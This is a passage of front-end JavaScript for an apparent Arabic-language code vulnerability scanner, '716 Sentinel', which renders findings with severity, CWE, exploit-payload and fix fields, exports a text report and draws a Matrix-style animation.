                            <div class="fix-code-block">${escapeHtml(r.vuln.fixCode)}</div>
                        </div>
                    </div>
                </div>
            </div>
        `).join('');
    }

    function toggleVuln(i) { document.getElementById('vc-' + i).classList.toggle('open'); }

    function renderCodeView(code, results) {
        const lines = code.split('\n');
        const vl = new Set();
        results.forEach(r => r.lines.forEach(l => vl.add(l)));
        $codeDisplay.innerHTML = lines.map((line, i) => {
            const n = i + 1;
            return `<div class="code-line${vl.has(n) ? ' vuln-line' : ''}"><span class="code-line-num">${n}</span><span class="code-line-text">${escapeHtml(line)}</span></div>`;
        }).join('');
    }

    function renderFullDetails(results) {
        if (!results.length) { $tabDetails.innerHTML = '<div class="empty-state"><span class="iconify" data-icon="lucide:shield-check"></span><h4>لا توجد تفاصيل</h4></div>'; return; }
        const sc = { critical: 'sev-critical', high: 'sev-high', medium: 'sev-medium', low: 'sev-low' };
        $tabDetails.innerHTML = results.map(r => `
            <div class="detail-card">
                <div class="detail-top">
                    <span class="cwe-tag">${r.vuln.id}</span>
                    <span class="sev-badge ${sc[r.vuln.severity]}">${r.vuln.severity.toUpperCase()}</span>
                    <span class="cwe-tag">${r.vuln.cwe}</span>
                    <span class="cwe-tag">${r.vuln.category}</span>
                </div>
                <h4 class="detail-name">${r.vuln.name}</h4>
                <div class="detail-label"><span class="iconify" data-icon="lucide:target"></span> الغرض من الاستغلال</div>
                <div class="detail-value" style="color:#ff6b7a">${r.vuln.benefit}</div>
                <div class="detail-label"><span class="iconify" data-icon="lucide:map-pin"></span> الأسطر المتأثرة</div>
                <div class="match-box">${r.lines.map(l => `<div class="match-row"><span class="match-ln">L${l}</span><span style="color:var(--text-dim); font-family:var(--mono)">${escapeHtml(r.lineText)}</span></div>`).join('')}</div>
                <div class="detail-label"><span class="iconify" data-icon="lucide:zap"></span> Payload للاستغلال</div>
                <div class="match-box" style="border-color:rgba(255,0,60,0.2)"><code style="font-family:var(--mono); font-size:0.78rem; color:#ff94a1; white-space:pre-wrap; word-break:break-all;">${escapeHtml(r.vuln.exploit)}</code></div>
                <div class="detail-label"><span class="iconify" data-icon="lucide:shield"></span> الإصلاح</div>
                <div class="detail-value">${r.vuln.fix}</div>
                <div class="detail-label"><span class="iconify" data-icon="lucide:code"></span> كود الإصلاح</div>
                <div class="fix-code-block">${escapeHtml(r.vuln.fixCode)}</div>
            </div>
        `).join('');
    }

    /* ============================================================
       التبويبات
       ============================================================ */
    function switchTab(tab) {
        document.querySelectorAll('.tab-btn').forEach(b => b.classList.remove('active'));
        document.querySelectorAll('.tab-panel').forEach(p => p.classList.remove('active'));
        document.querySelector(`.tab-btn[data-tab="${tab}"]`).classList.add('active');
        document.getElementById('tab-' + tab).classList.add('active');
    }

    /* ============================================================
       إعادة الفحص
       ============================================================ */
    function resetScanner() {
        $resultsSection.classList.add('hidden');
        $trainingSection.classList.add('hidden');
        $inputSection.classList.remove('hidden');
        $scanBar.style.width = '0%';
        $scanPercent.textContent = '0%';
        scanResults = null;
        document.querySelector('.content').scrollTo({ top: 0, behavior: 'smooth' });
    }

    /* ============================================================
       تصدير التقرير
       ============================================================ */
    function downloadReport() {
        if (!scanResults) return;
        const now = new Date().toLocaleString('ar-EG');
        let text = `╔══════════════════════════════════════╗\n`;
        text += `║     716 SENTINEL — RED TEAM REPORT     ║\n`;
        text += `╚══════════════════════════════════════╝\n\n`;
        text += `التاريخ: ${now}\n`;
        text += `عدد الثغرات: ${scanResults.length}\n\n`;
        text += `─`.repeat(50) + '\n\n';

        const c = { critical: 0, high: 0, medium: 0, low: 0 };
        scanResults.forEach(r => c[r.vuln.severity]++);
        text += `ملخص الخطورة:\n`;
        text += `  🔴 حرجة: ${c.critical}\n  🟠 عالية: ${c.high}\n  🟡 متوسطة: ${c.medium}\n  🔵 منخفضة: ${c.low}\n\n`;
        text += `─`.repeat(50) + '\n\n';

        scanResults.forEach((r, i) => {
            text += `[${i + 1}] ${r.vuln.name}\n`;
            text += `    ID: ${r.vuln.id} | CWE: ${r.vuln.cwe} | الخطورة: ${r.vuln.severity.toUpperCase()}\n`;
            text += `    الأسطر: ${r.lines.join(', ')}\n`;
            text += `    الغرض: ${r.vuln.benefit}\n`;
            text += `    الاستغلال: ${r.vuln.exploit.replace(/\n/g, ' | ')}\n`;
            text += `    الإصلاح: ${r.vuln.fix}\n\n`;
        });

        text += `─`.repeat(50) + '\n';
        text += `\nGenerated by 716 Sentinel v6.0 RedTeam\n`;

        const blob = new Blob([text], { type: 'text/plain;charset=utf-8' });
        const a = document.createElement('a');
        a.href = URL.createObjectURL(blob);
        a.download = '716_RedTeam_Report.txt';
        a.click();
        toast('تم تصدير التقرير بنجاح', 'info');
    }

    /* ============================================================
       Matrix Rain
       ============================================================ */
    function initMatrix() {
        const cv = document.getElementById('matrix-canvas');
        const ctx = cv.getContext('2d');
        cv.width = window.innerWidth;
        cv.height = window.innerHeight;
        const chars = '01アイウエオカキクケコ716<>/{}[];=+-*&^%$#@!SQLXSSRCE'.split('');
        const fs = 13;
        let cols = Math.floor(cv.width / fs);
        let drops = Array(cols).fill(1);
        window.addEventListener('resize', () => { cv.width = window.innerWidth; cv.height = window.innerHeight; cols = Math.floor(cv.width / fs); drops = Array(cols).fill(1); });

        function draw() {
            ctx.fillStyle = 'rgba(2,2,2,0.05)';
            ctx.fillRect(0, 0, cv.width, cv.height);
            ctx.fillStyle = '#00FF41';
            ctx.font = fs + 'px JetBrains Mono';
            for (let i = 0; i < drops.length; i++) {
                ctx.fillText(chars[Math.floor(Math.random() * chars.length)], i * fs, drops[i] * fs);
                if (drops[i] * fs > cv.height && Math.random() > 0.975) drops[i] = 0;
                drops[i]++;
            }
            requestAnimationFrame(draw);
        }
        draw();
    }

    /* ============================================================
       أدوات
       ============================================================ */
    function escapeHtml(s) { const d = document.createElement('div'); d.textContent = s; return d.innerHTML; }
    function delay(ms) { return new Promise(r => setTimeout(r, ms)); }

    function toast(msg, type = 'info') {
        const c = document.getElementById('toast-box');
        const icons = { info: 'lucide:info', error: 'lucide:x-circle' };
        const d = document.createElement('div');
        d.className = 'toast' + (type === 'error' ? ' error' : '');
        d.innerHTML = `<span class="iconify" data-icon="${icons[type] || icons.info}"></span> ${msg}`;
        c.appendChild(d);
        setTimeout(() => d.remove(), 2500);
    }

    /* ============================================================
       تشغيل
       ============================================================ */
    document.addEventListener('DOMContentLoaded', init);

    return { verify, startDeepAnalysis, downloadReport, toggleVuln, switchTab, resetScanner, loadSample, clearCode, toggleSidebar, showSection, goToWelcome };
})();
